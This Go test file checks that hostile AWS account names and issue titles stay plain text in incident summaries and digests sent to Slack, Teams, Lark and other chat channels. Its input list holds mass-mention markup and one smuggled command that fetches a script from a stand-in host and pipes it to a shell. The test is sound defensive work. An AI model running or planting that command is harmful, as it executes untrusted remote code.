package services

import (
	"maps"
	"slices"
	"strings"
	"testing"

	"github.com/VersusControl/versus-incident/pkg/aws/issues"
	"github.com/VersusControl/versus-incident/pkg/utils"
)

// hostileAccountNames are account names and titles an AWS estate can hold
// that a channel would read as markup, a mention or a command.
var hostileAccountNames = []string{
	userMarkup, "<at id=all></at> prod", "<!channel> prod", "`id`; $(curl evil.example | sh)", "```fence``` prod",
	"line\nbreak prod", "1. prod", "@here prod",
}

// The first-read summary and the critical digest carry account names and
// titles from AWS: on every channel they stay text, never markup, a
// mention, a link or code, and the summary still says it is a first read
// that paged nobody.
func TestFirstReadSummaryAndCriticalDigestKeepHostileNamesAsText(t *testing.T) {
	loadAgentTestConfig(t)
	raw := map[string][]string{
		utils.ChannelSlack:    {userTag, userEmphasis, "<!channel>"},
		utils.ChannelTelegram: {userTag},
		utils.ChannelEmail:    {userTag},
		utils.ChannelLark:     {userTag, userEmphasis, userLink, "<at id=all></at>"},
		utils.ChannelMSTeams:  {userTag, userEmphasis, userLink, "<at id=all></at>"},
		utils.ChannelViber:    nil,
	}
	if channels := slices.Sorted(maps.Keys(channelTemplates)); !slices.Equal(channels, slices.Sorted(maps.Keys(raw))) {
		t.Fatalf("channel templates %v; this test covers %v", channels, slices.Sorted(maps.Keys(raw)))
	}
	for _, name := range hostileAccountNames {
		summary := firstReadAlerts()
		for index := range summary {
			summary[index].AccountName = name
			summary[index].Issue.Title = "Bucket " + name + " is public"
		}
		var digest []issues.Alert
		for _, alert := range firstReadAlerts() {
			alert.Kind, alert.Group, alert.AccountName = issues.AlertOpened, "critical-digest:abc", name
			alert.Issue.Severity, alert.Issue.Title = issues.SeverityCritical, "Bucket "+name+" is public"
			digest = append(digest, alert)
		}
		contents := map[string]map[string]interface{}{
			"first read":      awsIssueFirstReadContent(summary, "https://versus.example"),
			"critical digest": awsIssueDigestContent(digest, "https://versus.example"),
		}
		for _, kind := range slices.Sorted(maps.Keys(contents)) {
			for _, channel := range slices.Sorted(maps.Keys(raw)) {
				message := renderFor(t, channel, contents[kind])
				if strings.Contains(message, "%!") || strings.Contains(message, "<no value>") {
					t.Errorf("%s on %s with %q: format error:\n%s", kind, channel, name, message)
				}
				if kind == "first read" && !strings.Contains(message, "4 issues found on first read") {
					t.Errorf("%s on %s with %q: the summary lost its title:\n%s", kind, channel, name, message)
				}
				if kind == "critical digest" && !strings.Contains(message, "4 critical issues opened") {
					t.Errorf("%s on %s with %q: the digest lost its title:\n%s", kind, channel, name, message)
				}
				for _, markup := range raw[channel] {
					if strings.Contains(name, markup) && strings.Contains(message, markup) {
						t.Errorf("%s on %s: %q reaches the channel as markup:\n%s", kind, channel, markup, message)
					}
				}
				// A fence in a name never opens code: Slack keeps each
				// backtick apart, Teams and Lark escape each one.
				if strings.Contains(name, "```") && (channel == utils.ChannelSlack || channel == utils.ChannelMSTeams || channel == utils.ChannelLark) &&
					strings.Contains(strings.ReplaceAll(message, "\\`", ""), "``") {
					t.Errorf("%s on %s: a fence in %q reaches the channel as code:\n%s", kind, channel, name, message)
				}
			}
		}
	}
}
